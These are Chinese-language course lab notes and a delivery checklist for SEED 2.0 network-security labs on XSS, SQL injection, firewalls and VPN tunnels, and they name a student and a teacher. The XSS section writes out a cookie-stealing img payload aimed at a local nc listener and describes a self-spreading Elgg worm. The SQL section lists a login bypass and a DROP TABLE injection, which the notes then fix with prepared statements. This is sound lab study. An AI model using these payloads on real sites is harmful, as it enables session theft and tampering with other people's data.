# 网络攻击与防御 · 实验二～五（记录与交付清单）

> 承接 `netsec-实验一.md`。课程：网络攻击与防御实验（任课教师：王逍），
> 身份目录 `/home/seed/161/exp1..exp5`，报告封面统一：班级 02、学号 20241120161、姓名 廖川缘、序号 30。
> 报告命名均为 `02+30+20241120161.docx`，按实验放在 `task/顺便完成网络攻防的作业/实验N/` 下。

## 交付清单

| 实验 | 手册（SEED 2.0） | 报告 | 页数 | 截图 |
|------|------------------|------|------|------|
| 实验一 环境变量与 Set-UID | Environment Variable and Set-UID | `实验1/02+30+20241120161.docx` | 22 | `screenshots/netsec1` 18 张 |
| 实验二 跨站脚本 XSS | Web_XSS_Elgg | `实验2/02+30+20241120161.docx` | 13 | `screenshots/netsec2` 10 张 |
| 实验三 SQL 注入 | Web_SQL_Injection | `实验3/02+30+20241120161.docx` | 14 | `screenshots/netsec3` 9 张 |
| 实验四 防火墙 | Firewall | `实验4/02+30+20241120161.docx` | 17 | `screenshots/netsec4` 10 张 |
| 实验五 VPN 隧道 | VPN_Tunnel | `实验5/02+30+20241120161.docx` | 11 | `screenshots/netsec5` 4 张 |

## 实验二（XSS，Elgg）

- 环境：`docker-compose` 启动 elgg(10.9.0.5) + mysql(10.9.0.6)，`/etc/hosts` 加 `www.seed-server.com`
- Task 1：samy 资料页注入 `<script>alert("XSS-161")</script>`，boby 访问时弹窗
- Task 2：`alert(document.cookie)` 读出 boby 的 `Elgg=` 会话 Cookie
- Task 3：`<img src=http://10.9.0.1:5555?c=...>`，本机 `nc -lknv 5555` 收到 Cookie
- Task 4/5/6：读取 `elgg.security.token` 与 `elgg.session.user`，Ajax 加好友、改资料、自传播蠕虫；
  charlie 访问 samy 页面后其资料被写入蠕虫代码，好友列表出现 samy
- 踩坑：蠕虫 JS 引号被多重转义导致语法错误；编辑器富文本模式会改写 payload，须用 Edit HTML

## 实验三（SQL 注入）

- 环境：`docker-compose` 启动 www(10.9.0.5) + mysql(10.9.0.6)，库 `sqllab_users`、表 `credential`
- Task 1：mysql 查询 6 名员工（Alice 20000、Boby 30000、Admin 400000 等）
- Task 2：登录绕过 `Admin'#`（网页与 curl 两种方式）；堆叠查询 `; DROP TABLE` 被 mysqli 拒绝
- Task 3：UPDATE 注入改 Alice 工资 99999、改 Boby 工资为 1、改 Boby 密码为 161 并登录成功
- Task 4：把 `unsafe_home.php` 与 `unsafe_edit_backend.php` 改为 prepared statement，
  两类注入均失效（登录返回 does not exist、工资保持 20000）
- 踩坑：`mysqli query()` 只允许单语句；PHP 改完要 `php -l` 与 `docker cp` 确认生效

## 实验四（防火墙）

- 环境：`seed-router`（10.9.0.11 / 192.168.60.11）+ hostA(10.9.0.5) + host1/2/3(192.168.60.5/6/7)
- Task 1.A：编译/加载/卸载 hello 内核模块
- Task 1.B：`seedFilter_done.c` —— `printInfo` 挂 5 个钩子、blockUDP(8.8.8.8:53)、
  blockPing(ICMP echo)、blockTelnet(TCP 23)，dig/ping/telnet 均被阻断
- Task 2.A/B/C：iptables 保护路由器（只放行 ping）、保护内网（FORWARD 方向控制）、保护内网 telnet 服务器
- Task 3.A/B：conntrack 查看 ICMP/UDP 表项与超时（30s）、有状态防火墙（NEW/ESTABLISHED）规则
- Task 4：`limit` 限速，12 个 ping 只有 5 个通过（58.33% 丢包）
- Task 5：`statistic nth` + DNAT 做 UDP 负载均衡（三台后端都收到包，分布 5/2/1 不够均匀，
  原因是 UDP 无连接与接收端缓冲，已在报告中说明）

## 实验五（VPN 隧道）

- 环境：`client-10.9.0.5` + `server-router` + 内网 `host-192.168.60.5/6`，容器映射 `/dev/net/tun`
- Task 1：连通性验证（客户端可 ping 服务器、不可 ping 内网；服务器可 ping 内网）
- Task 2.a/b：`tun.py` 创建 tun0；改为 `liao%d` 得 liao0，并配置 192.168.53.1/24 与路由
- Task 2.c/d：`tun_read.py` 解析读到的 IP 包源/目的地址；`tun_write.py` 向 TUN 写入构造的 ICMP 包
- Task 3/4/5：自写 `vpnclient.py` / `vpnserver.py` 实现 IP-in-UDP 隧道，
  客户端 ping 192.168.60.5 成功（0% 丢包，RTT <1ms），双向流量打通
- 未完成：Task 6（隧道中断）、Task 7（主机 V 路由）、Task 8（站点间 VPN）、Task 9（TAP），
  已在报告“存在的问题”中说明

## 工程与脚本

| 文件 | 用途 |
|------|------|
| `script/netsec_common.py` | 按课程模板生成报告的公共库（封面/登记表/章节裁剪/插图/字体修正） |
| `script/build_netsec_doc.py` | 实验一报告（早期独立脚本） |
| `script/build_netsec_exp2.py` ~ `exp5.py` | 实验二~五报告生成 |
| `script/run_netsec_exp1.py` | 实验一截图与实验执行（分 a/b/c 三阶段） |
| `script/netsec_sources/` | 自写 C/Python/内核模块源码（seedFilter_done.c、vpnclient.py、vpnserver.py、tun_*.py 等） |

## 通用坑

1. 模板正文 run 的字体是 `-apple-system`，不处理会导致英文渲染成希腊字母 → 插入内容时强制宋体/Times New Roman。
2. xdotool 敲中文会掉字符、单引号会把 shell 挂住 → 终端命令一律 ASCII，payload 用 URL 编码变量。
3. 所有 SEED 2.0 网络实验共用 10.9.0.0/24 网段，必须一个实验一个 `docker-compose down` 后再起下一个。
4. 截图前先 `clear` 并控制输出行数（默认 21 行、缩小一档 25 行），网络类命令要留足 timeout 等待。
